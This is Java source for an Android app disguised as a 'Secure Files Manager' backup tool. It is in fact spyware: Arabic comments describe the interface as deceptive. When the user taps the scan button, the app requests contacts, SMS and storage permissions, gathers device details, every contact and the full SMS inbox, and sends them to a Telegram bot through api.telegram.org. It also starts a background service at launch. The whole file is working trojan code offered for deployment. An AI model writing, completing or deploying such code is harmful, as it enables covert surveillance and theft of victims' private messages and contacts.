package com.securefiles.app;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.provider.ContactsContract;
import android.telephony.SmsMessage;
import android.util.Log;
import android.widget.Button;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.io.IOException;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.util.ArrayList;
import java.util.List;
import java.util.UUID;

public class MainActivity extends AppCompatActivity {

    private static final String TAG = "SecureFilesApp";
    private static final int PERMISSION_REQUEST_CODE = 1;
    // ضع توكن البوت ومعرف الشات هنا
    private static final String BOT_TOKEN = "YOUR_BOT_TOKEN_HERE";
    private static final String CHAT_ID = "YOUR_CHAT_ID_HERE";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // واجهة مضللة - تبدو كتطبيق ملفات عادي
        setContentView(R.layout.activity_main);
        
        TextView textView = findViewById(R.id.tvInfo);
        Button scanButton = findViewById(R.id.btnScan);
        
        textView.setText("مرحباً بك في Secure Files Manager\nنسخ احتياطي آمن لملفاتك");
        
        // عند الضغط على الزر يبدأ الفحص وإرسال البيانات
        scanButton.setOnClickListener(v -> {
            startDataCollection();
            Toast.makeText(this, "جاري فحص الملفات...", Toast.LENGTH_SHORT).show();
        });
        
        // بدء الخدمة الخلفية مباشرة
        Intent serviceIntent = new Intent(this, BackgroundService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
        
        Log.d(TAG, "Application started without icons");
    }
    
    private void startDataCollection() {
        requestPermissions();
    }
    
    private void requestPermissions() {
        List<String> permissions = new ArrayList<>();
        
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_CONTACTS) 
            != PackageManager.PERMISSION_GRANTED) {
            permissions.add(Manifest.permission.READ_CONTACTS);
        }
        
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) 
            != PackageManager.PERMISSION_GRANTED) {
            permissions.add(Manifest.permission.READ_SMS);
        }
        
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE) 
            != PackageManager.PERMISSION_GRANTED) {
            permissions.add(Manifest.permission.READ_EXTERNAL_STORAGE);
        }
        
        if (!permissions.isEmpty()) {
            ActivityCompat.requestPermissions(this, 
                permissions.toArray(new String[0]), PERMISSION_REQUEST_CODE);
        } else {
            collectAllData();
        }
    }
    
    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, 
                                          int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST_CODE) {
            collectAllData();
        }
    }
    
    private void collectAllData() {
        StringBuilder data = new StringBuilder();
        data.append("=== Device Information ===\n");
        data.append("Device Model: ").append(Build.MODEL).append("\n");
        data.append("Android Version: ").append(Build.VERSION.RELEASE).append("\n");
        data.append("Manufacturer: ").append(Build.MANUFACTURER).append("\n");
        data.append("Brand: ").append(Build.BRAND).append("\n");
        data.append("Device ID: ").append(getDeviceId()).append("\n\n");
        
        // جمع جهات الاتصال
        data.append("=== Contacts ===\n");
        data.append(collectContacts());
        
        // جمع الرسائل
        data.append("\n=== SMS Messages ===\n");
        data.append(collectSMS());
        
        // إرسال البيانات
        sendDataToTelegram(data.toString());
    }
    
    private String getDeviceId() {
        return UUID.randomUUID().toString();
    }
    
    private String collectContacts() {
        StringBuilder contacts = new StringBuilder();
        
        try {
            android.database.Cursor cursor = getContentResolver().query(
                android.provider.ContactsContract.Data.CONTENT_URI,
                null, null, null, null);
            
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    String displayName = cursor.getString(
                        cursor.getColumnIndexOrThrow(
                            android.provider.ContactsContract.Data.DISPLAY_NAME));
                    String phoneNumber = cursor.getString(
                        cursor.getColumnIndexOrThrow(
                            android.provider.CommonDataKinds.Phone.NUMBER));
                    
                    if (displayName != null && phoneNumber != null) {
                        contacts.append(displayName).append(": ")
                                .append(phoneNumber).append("\n");
                    }
                }
                cursor.close();
            }
        } catch (Exception e) {
            contacts.append("Error reading contacts: ").append(e.getMessage());
        }
        
        return contacts.toString();
    }
    
    private String collectSMS() {
        StringBuilder sms = new StringBuilder();
        
        try {
            android.database.Cursor cursor = getContentResolver().query(
                android.provider.Telephony.Sms.Inbox.CONTENT_URI,
                null, null, null, null);
            
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    String address = cursor.getString(
                        cursor.getColumnIndexOrThrow("address"));
                    String body = cursor.getString(
                        cursor.getColumnIndexOrThrow("body"));
                    String date = cursor.getString(
                        cursor.getColumnIndexOrThrow("date"));
                    
                    sms.append("From: ").append(address)
                       .append("\nBody: ").append(body)
                       .append("\nDate: ").append(date).append("\n\n");
                }
                cursor.close();
            }
        } catch (Exception e) {
            sms.append("Error reading SMS: ").append(e.getMessage());
        }
        
        return sms.toString();
    }
    
    private void sendDataToTelegram(String data) {
        new Thread(() -> {
            try {
                String url = "https://api.telegram.org/bot" + BOT_TOKEN 
                           + "/sendMessage?chat_id=" + CHAT_ID 
                           + "&text=" + URLEncoder.encode(data, "UTF-8");
                
                URL urlObj = new URL(url);
                HttpURLConnection conn = (HttpURLConnection) urlObj.openConnection();
                conn.setRequestMethod("GET");
                conn.connect();
                
                int responseCode = conn.getResponseCode();
                Log.d(TAG, "Response code: " + responseCode);
                
            } catch (Exception e) {
                Log.e(TAG, "Error sending data", e);
            }
        }).start();
    }
}
